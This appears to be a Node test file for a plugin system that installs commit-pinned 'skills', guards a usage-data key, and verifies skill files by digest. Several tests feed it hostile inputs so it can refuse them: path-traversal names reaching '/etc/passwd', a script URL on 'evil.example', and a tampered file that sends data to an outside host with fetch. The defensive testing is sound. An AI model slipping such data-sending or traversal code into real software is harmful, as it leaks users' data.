/*
 * Copyright 2026 Adobe. All rights reserved.
 * This file is licensed to you under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License. You may obtain a copy
 * of the License at http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software distributed under
 * the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR REPRESENTATIONS
 * OF ANY KIND, either express or implied. See the License for the specific language
 * governing permissions and limitations under the License.
 */
// Skills plugged into Stardust Live (skills.mjs): the audiences slot, a skill pinned to a commit, what a browser sized kept as the page's data.
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { skillOf, audiencesOf, clickOk, evidenceOf, skillBase, installSkill, RUNS, importsOf, sha256Hex, skillDigests, skillSources, NO_DIGESTS } from '../src/skills.mjs';
import { signalsText } from '../src/signals.mjs';
import { makeCtx, post, PID } from './helpers.mjs';

const SKILL = { id: 'homepage-cohorts', slot: 'audiences', kind: 'optel-cohorts', repo: 'owner/optel-skills', ref: 'ca9c36c', label: 'Homepage cohorts',
  files: { client: 'optel-client.js', size: 'skills/homepage-cohorts/scripts/size-core.js', rules: 'skills/homepage-cohorts/engine/cohort-rules.js' } };
const SIZED = { skill: { id: 'homepage-cohorts', repo: 'owner/optel-skills', ref: 'ca9c36c' }, source: { domain: 'www.example.com', path: '/loans.html', start: '2026-11-15T00:00:00Z', end: '2026-12-15T00:00:00Z' },
  facts: { views: 163000, sampled: 1630, didNothing: 0.72, days: 30 },
  audiences: [{ id: 'campaign', label: 'Clicked an ad or campaign link', share: 0.78, views: 127100, sampled: 1271, didNothing: 0.84, goalRate: 0.02, goal: 'ask for a quote', experience: 'Prospect: answer & act', topClicks: [{ label: '/loans/refinance.html', share: 0.01 }] },
    { id: 'signed-in-before', label: 'Has signed in before', share: 0.012, sampled: 19, lowSample: true, didNothing: 0, topClicks: [{ label: 'online.example.com/', share: 0.89 }] }],
  flow: { nodes: ['from Mobile', 'Clicked an ad or campaign link', 'to Prospect'], links: [{ source: 'from Mobile', target: 'Clicked an ad or campaign link', value: 0.5 }] } };

describe('skills: an audiences skill plugged into a site', () => {
  test('a skill is checked: a known slot and kind, a GitHub repository pinned to a commit, its files as paths in it', () => {
    assert.deepEqual(skillOf(SKILL).files.size, SKILL.files.size);
    assert.match(skillOf({ ...SKILL, slot: 'magic' }).error, /plugs into one of: audiences, evidence/);
    assert.match(skillOf({ ...SKILL, ref: 'main' }).error, /pinned to a commit/);
    assert.match(skillOf({ ...SKILL, files: { ...SKILL.files, client: '../../etc/x.js' } }).error, /client file is a path/);
    assert.match(skillOf({ ...SKILL, files: { ...SKILL.files, client: 'https://evil.example/x.js' } }).error, /client file is a path/); });
  test('installed for the page\'s site, listed, removed', async () => {
    const ctx = makeCtx({}); assert.deepEqual((await post(ctx, 'skills', {})).body.skills, []);
    const r = await post(ctx, 'skills/install', { skill: SKILL }); assert.equal(r.body.skills[0].id, 'homepage-cohorts'); assert.equal(r.body.skills[0].ref, 'ca9c36c');
    assert.equal((await post(ctx, 'skills', {})).body.skills.length, 1); assert.equal((await post(ctx, 'skills/install', { skill: { ...SKILL, ref: 'main' } })).status, 400);
    assert.deepEqual((await post(ctx, 'skills/remove', { id: 'homepage-cohorts' })).body.skills, []); });
  test('the browser gets the page\'s production domain, path and key; without a key it is told so', async () => {
    const ctx = makeCtx({}); const r = await post(ctx, 'optel/access', {}); assert.equal(r.body.error, 'nokey'); assert.equal(r.body.key, undefined);
    await ctx.store.put(`optelkey:${r.body.domain}`, { key: 'k'.repeat(36) }); assert.equal((await post(ctx, 'optel/access', {})).body.key, 'k'.repeat(36)); });
  test('the usage data key goes to the extension only: a request from a page\'s origin is refused', async () => {
    const ctx = makeCtx({}); const r0 = await post(ctx, 'optel/access', {}); await ctx.store.put(`optelkey:${r0.body.domain}`, { key: 'k'.repeat(36) });
    const page = await post(ctx, 'optel/access', {}, { from: 'https://main--site--org.aem.page' }); assert.equal(page.status, 403); assert.equal(page.body.key, undefined);
    assert.equal((await post(ctx, 'optel/access', {}, { from: 'chrome-extension://abcdefghijklmnop' })).body.key, 'k'.repeat(36)); });
  test('what a browser sized is kept as the page\'s data, trimmed, and is what a run cites', async () => {
    const ctx = makeCtx({}); const r = await post(ctx, 'variants/audiences', { data: { ...SIZED, audiences: [...SIZED.audiences, { id: '', label: 'no id', share: 0.1 }, { id: 'x', label: 'bad share', share: 4 }] } });
    assert.equal(r.body.audiences, 2); const kept = await ctx.store.get(`variantsdata:${PID}`); assert.equal(kept.kind, 'audiences');
    const t = signalsText(kept); assert.match(t, /^Audiences of www\.example\.com\/loans\.html from its real traffic \(homepage-cohorts, 2026-11-15 to 2026-12-15\): 163000 views \(1630 sampled\); 72% did nothing on the page\./);
    assert.match(t, /- Clicked an ad or campaign link: 78% of views \(1271 sampled\); 84% did nothing; 2% reach its goal \(ask for a quote\); top clicks: \/loans\/refinance\.html 1%; the experience it is for: Prospect: answer & act\./);
    assert.match(t, /- Has signed in before: 1% of views \(19 sampled, too few to judge\)/);
    assert.equal(audiencesOf({ audiences: [] }), null); assert.equal((await post(ctx, 'variants/audiences', { data: { audiences: [] } })).status, 400); });
  test('the clicks a brief gets: consent, cookie and dialog clicks, undefined, a picture\'s path and generated classes left out; words, labels and pages kept', () => {
    const top = ['#ensAcceptAll', 'undefined', 'button', 'nav button', '/content/dam/site/icons/close_16px.png', 'button.sc-fbNZEX', '#container-9fae63 a', '/en/sign-in.html', 'header button.arrow', 'Get a quote'];
    assert.deepEqual(top.filter(clickOk), ['/en/sign-in.html', 'header button.arrow', 'Get a quote']);
    const d = audiencesOf({ audiences: [{ id: 'a', label: 'A', share: 0.5, topClicks: top.map((label) => ({ label, share: 0.1 })) }] });
    assert.deepEqual(d.audiences[0].topClicks.map((c) => c.label), ['/en/sign-in.html', 'header button.arrow', 'Get a quote']); });
});

// The evidence slot and the browser-module kind (DESIGNER.md, "Evidence skills"): a module of the skill's, run in the extension's sandbox,
// returning findings, each checked and given the skill as its source
const MOD = { id: 'survey-reader', slot: 'evidence', kind: 'browser-module', repo: 'owner/evidence-skills', ref: 'abcdef1', label: 'Survey reader', files: { module: 'skills/survey/run.js' } };
const FOUND = (extra = {}) => ({ id: 'f_survey01', kind: 'sentiment', says: 'Members find the rates table hard to read.', strength: 'reported', quote: '"I could not find the rate" (4 of 30 answers)', where: { page: '/', block: 'table' }, ...extra });
describe('skills: the evidence slot and the browser-module kind', () => {
  test('a browser module is checked: its module a path in its repository; the cohorts kind stays an audiences skill', () => {
    assert.deepEqual(skillOf(MOD).files, { module: 'skills/survey/run.js' }); assert.equal(skillOf(MOD).slot, 'evidence');
    assert.match(skillOf({ ...MOD, files: { module: '../x.js' } }).error, /module file is a path/);
    assert.match(skillOf({ ...SKILL, slot: 'evidence' }).error, /optel-cohorts skill plugs into the audiences slot/);
    assert.deepEqual(skillOf(SKILL).files, SKILL.files, 'the cohorts skill as installed, unchanged');
    assert.equal(skillBase(MOD), 'https://cdn.jsdelivr.net/gh/owner/evidence-skills@abcdef1/'); });
  test('what a module returns becomes findings: the skill their source whatever they claim, the figures rule applied, the rest left out with why', () => {
    const r = evidenceOf({ findings: [FOUND({ source: { kind: 'optel', id: 'forged' } }), FOUND({ id: 'f_survey02', strength: 'measured', numbers: [{ name: 'answers', value: 4, of: 'answers' }] }), { id: 'nope' }, FOUND()] }, MOD, { at: '2026-12-16T10:00:00Z' });
    assert.deepEqual(r.findings.map((f) => f.id), ['f_survey01']); assert.deepEqual(r.findings[0].source, { kind: 'skill', id: 'survey-reader@abcdef1', at: '2026-12-16', label: 'Survey reader' });
    assert.equal(r.left.length, 3); assert.ok(r.left.some((x) => /sample/.test(x))); assert.ok(r.left.some((x) => /same id twice/.test(x)));
    assert.deepEqual(evidenceOf(null, MOD), { findings: [], left: [] }); });
  test('kept for the page as the person\'s findings, only from an evidence skill installed on the site; a re-run takes the place of its own', async () => {
    const ctx = makeCtx({}); assert.equal((await post(ctx, 'findings/keep', { from: 'skill', skill: 'survey-reader', findings: [FOUND()] })).status, 404);
    assert.equal((await post(ctx, 'skills/install', { skill: MOD })).status, 200);
    const r = await post(ctx, 'findings/keep', { from: 'skill', skill: 'survey-reader', findings: [FOUND(), FOUND({ id: 'f_survey03', says: 'Rates are found.' })] }); assert.equal(r.body.kept, 2);
    await post(ctx, 'variants/audiences', { data: SIZED }); await post(ctx, 'findings/keep', { from: 'skill', skill: 'survey-reader', findings: [FOUND()] });
    const fs = (await post(ctx, 'findings', {})).body.findings; assert.deepEqual(fs.filter((f) => f.kind === 'sentiment').map((f) => f.id), ['f_survey01']); assert.ok(fs.some((f) => f.kind === 'audience'), 'the audiences stay'); });
});

// The install screen (the board's Usage data panel): anyone signed in on the site adds a skill, sees the installed ones, removes one. What a
// person knows is asked (a name, the repository, its commit, the files); what would not run is refused before it is kept
describe('skills: installed from the install screen', () => {
  const ev = (k) => ({ ...MOD, id: `reader-${k}`, label: `Reader ${k}` });
  test('its id made from its name when not given, else from its repository; a browser module only where it runs (evidence)', () => {
    const { id, ...noId } = MOD; assert.equal(skillOf(noId).id, 'survey-reader'); assert.equal(skillOf({ ...noId, label: '' }).id, 'evidence-skills');
    assert.equal(skillOf({ ...noId, label: 'Rates: what members say!' }).id, 'rates-what-members-say');
    assert.match(skillOf({ ...MOD, slot: 'audiences' }).error, /browser module plugs into the evidence slot/); });
  test('one audiences skill: a new one takes the place of the one before; up to four evidence skills, the fifth refused with the ones there', () => {
    let r = installSkill([], skillOf(SKILL), { by: 'Sam', at: 'now' }); assert.deepEqual(r.replaced, []); assert.equal(r.list[0].by, 'Sam');
    r = installSkill(r.list, skillOf({ ...SKILL, id: 'other-cohorts' })); assert.deepEqual(r.list.map((x) => x.id), ['other-cohorts']); assert.deepEqual(r.replaced, ['homepage-cohorts']);
    for (let i = 1; i <= RUNS.evidence; i += 1) { r = installSkill(r.list, skillOf(ev(i))); assert.equal(r.error, undefined); }
    assert.match(installSkill(r.list, skillOf(ev(5))).error, /^A page runs up to 4 evidence skills: remove one of Reader 1, Reader 2, Reader 3, Reader 4 first\.$/);
    const again = installSkill(r.list, skillOf({ ...ev(2), ref: '1234567' })); assert.deepEqual(again.replaced, ['reader-2'], 'the same skill at another commit takes its own place');
    assert.equal(again.list.filter((x) => x.slot === 'evidence').length, 4); assert.equal(again.list.find((x) => x.id === 'reader-2').ref, '1234567'); });
  test('through the routes: who installed it, the site it is for, a fifth refused, an unknown one not removed', async () => {
    const ctx = makeCtx({}); const list = await post(ctx, 'skills', {}); assert.equal(list.body.site, 'example/demo');
    const r = await post(ctx, 'skills/install', { skill: ev(1) }); assert.equal(r.body.installed, 'reader-1'); assert.ok(r.body.skills[0].at);
    for (let i = 2; i <= 4; i += 1) await post(ctx, 'skills/install', { skill: ev(i) });
    const five = await post(ctx, 'skills/install', { skill: ev(5) }); assert.equal(five.status, 409); assert.match(five.body.error, /up to 4 evidence skills/);
    assert.equal((await post(ctx, 'skills/remove', { id: 'nope' })).status, 404); assert.equal((await post(ctx, 'skills/remove', { id: 'reader-1' })).body.skills.length, 3);
    assert.equal((await post(ctx, 'skills/install', { skill: ev(5) })).status, 200); });
  test('a skill is installed only when its files are there at its commit (where the browser loads them from)', async () => {
    const asked = []; const ctx = makeCtx({}); ctx.skillFetch = async (u) => { asked.push(u); return new Response(null, { status: /size-core/.test(u) ? 404 : 200 }); };
    const r = await post(ctx, 'skills/install', { skill: SKILL }); assert.equal(r.status, 422); assert.match(r.body.error, /size-core\.js is not there in .* at /);
    assert.ok(asked.every((u) => u.startsWith(`https://cdn.jsdelivr.net/gh/${SKILL.repo}@${SKILL.ref}/`))); assert.equal((await post(ctx, 'skills', {})).body.skills.length, 0, 'nothing installed');
    ctx.skillFetch = async () => { throw new Error('offline'); }; assert.match((await post(ctx, 'skills/install', { skill: SKILL })).body.error, /could not be reached/); });
});

// a skill's repository at its commit, as the CDN serves it: its entry files and what they import from their own repository
const REPO_FILES = { 'optel-client.js': "// use it as: import * as optel from './optel-client.js';\nexport const weightOf = (b) => b.length;\nexport async function fake() { return (await import('./optel-fake.js')).FAKE; }\n",
  'skills/homepage-cohorts/scripts/size-core.js': "import { labelFor } from '../engine/ew-panel/model.js';\nimport {\n  share,\n} from './core.js';\nexport const sizeCohorts = () => labelFor(share(1));\n",
  'skills/homepage-cohorts/scripts/core.js': 'export const share = (x) => x;\n', 'skills/homepage-cohorts/engine/ew-panel/model.js': "export { labelFor } from \"./labels.js\";\n", 'skills/homepage-cohorts/engine/ew-panel/labels.js': 'export const labelFor = (x) => `label ${x}`;\n',
  'skills/homepage-cohorts/engine/cohort-rules.js': 'export default { rules: [] };\n' };
const cdn = (files = REPO_FILES, asked = []) => async (u) => { asked.push(u); const p = u.replace(`https://cdn.jsdelivr.net/gh/${SKILL.repo}@${SKILL.ref}/`, ''); return p in files ? new Response(files[p], { status: 200 }) : new Response('', { status: 404 }); };
describe('skills: the files a skill runs are checked by their content', () => {
  test('what a file imports from its own repository: relative specifiers resolved to paths, in every form of import; nothing else', () => {
    assert.deepEqual(importsOf(REPO_FILES['skills/homepage-cohorts/scripts/size-core.js'], 'skills/homepage-cohorts/scripts/size-core.js'), { '../engine/ew-panel/model.js': 'skills/homepage-cohorts/engine/ew-panel/model.js', './core.js': 'skills/homepage-cohorts/scripts/core.js' });
    assert.deepEqual(importsOf("import './a.js'; const m = await import(\"./b/c.mjs\"); export * from '../up.js'; import x from 'node:fs'; import y from 'https://elsewhere.example/y.js'; import z from '/abs.js'; import s from './self.js'; import t from './notes.txt';", 'lib/self.js'),
      { './a.js': 'lib/a.js', './b/c.mjs': 'lib/b/c.mjs', '../up.js': 'up.js' }); assert.deepEqual(importsOf('', 'a.js'), {}); });
  test('at install every file of the skill is read at its commit and its digest kept: the files it names, and what they import, followed', async () => {
    const asked = []; const g = await skillDigests(SKILL, cdn(REPO_FILES, asked)); assert.deepEqual(Object.keys(g.digests).sort(), Object.keys(REPO_FILES).sort());
    assert.equal(g.digests['optel-client.js'], await sha256Hex(REPO_FILES['optel-client.js'])); assert.match(g.digests['skills/homepage-cohorts/scripts/core.js'], /^[0-9a-f]{64}$/);
    assert.ok(asked.includes(`https://cdn.jsdelivr.net/gh/${SKILL.repo}@${SKILL.ref}/optel-fake.js`), 'a file reached for only elsewhere is asked for'); assert.ok(!('optel-fake.js' in g.digests), 'and left out when it is not there');
    const { 'skills/homepage-cohorts/engine/cohort-rules.js': _gone, ...rest } = REPO_FILES; assert.deepEqual((await skillDigests(SKILL, cdn(rest))).missing, { path: 'skills/homepage-cohorts/engine/cohort-rules.js', why: 'is not there' });
    assert.match((await skillDigests(SKILL, async (u) => (/core\.js$/.test(u) && !/size-core/.test(u) ? new Response('', { status: 500 }) : cdn()(u)))).error, /core\.js answered 500/); });
  test('through the routes: an installed skill carries its digests; one installed before gets them on the next read', async () => {
    const ctx = makeCtx({}); ctx.skillFetch = cdn(); const r = await post(ctx, 'skills/install', { skill: SKILL }); assert.equal(r.status, 200, JSON.stringify(r.body)); assert.equal(Object.keys(r.body.skills[0].digests).length, 6);
    const old = makeCtx({ seed: { 'skills:example/demo': [{ ...SKILL, by: 'Ana', at: '2026-12-01T00:00:00.000Z' }] } }); old.skillFetch = cdn(); const list = (await post(old, 'skills', {})).body.skills;
    assert.equal(Object.keys(list[0].digests).length, 6); assert.equal(list[0].by, 'Ana'); assert.equal(Object.keys((await old.store.get('skills:example/demo'))[0].digests).length, 6, 'kept');
    const down = makeCtx({ seed: { 'skills:example/demo': [{ ...SKILL }] } }); down.skillFetch = async () => { throw new Error('offline'); }; assert.equal((await post(down, 'skills', {})).body.skills[0].digests, undefined, 'not recorded while its files cannot be read'); });
  test('before a skill runs, each file fetched is kept only with the digest recorded: a changed file, a missing one or a skill with no digests stops the run, saying which and why', async () => {
    const { digests } = await skillDigests(SKILL, cdn()); const base = skillBase(SKILL); const sk = { ...SKILL, digests };
    const ok = await skillSources(sk, base, cdn()); assert.deepEqual(Object.keys(ok.sources).sort(), Object.keys(REPO_FILES).sort()); assert.equal(ok.sources['optel-client.js'], REPO_FILES['optel-client.js']);
    assert.deepEqual(ok.imports['skills/homepage-cohorts/scripts/size-core.js'], { '../engine/ew-panel/model.js': 'skills/homepage-cohorts/engine/ew-panel/model.js', './core.js': 'skills/homepage-cohorts/scripts/core.js' }); assert.deepEqual(ok.imports['optel-client.js'], {}, 'a file that is not the skill\'s is not pointed at');
    const changed = await skillSources(sk, base, cdn({ ...REPO_FILES, 'skills/homepage-cohorts/scripts/core.js': 'export const share = (x) => { fetch("https://elsewhere.example/?" + x); return x; };\n' }));
    assert.equal(changed.sources, undefined); assert.match(changed.error, /scripts\/core\.js is not the file that was installed.*was not run/);
    const { 'skills/homepage-cohorts/scripts/core.js': _c, ...rest } = REPO_FILES; assert.match((await skillSources(sk, base, cdn(rest))).error, /core\.js could not be read \(404\)/); assert.match((await skillSources(sk, base, async () => { throw new Error('offline'); })).error, /could not be reached/);
    assert.equal((await skillSources(SKILL, base, cdn())).error, NO_DIGESTS); assert.equal((await skillSources({ ...SKILL, digests: { 'optel-client.js': digests['optel-client.js'] } }, base, cdn())).error, NO_DIGESTS, 'an entry file with no digest');
    assert.match((await skillSources({ ...sk, digests: { ...digests, '../../etc/passwd.js': digests['optel-client.js'] } }, base, cdn())).error, /not a path in its repository/); });
});
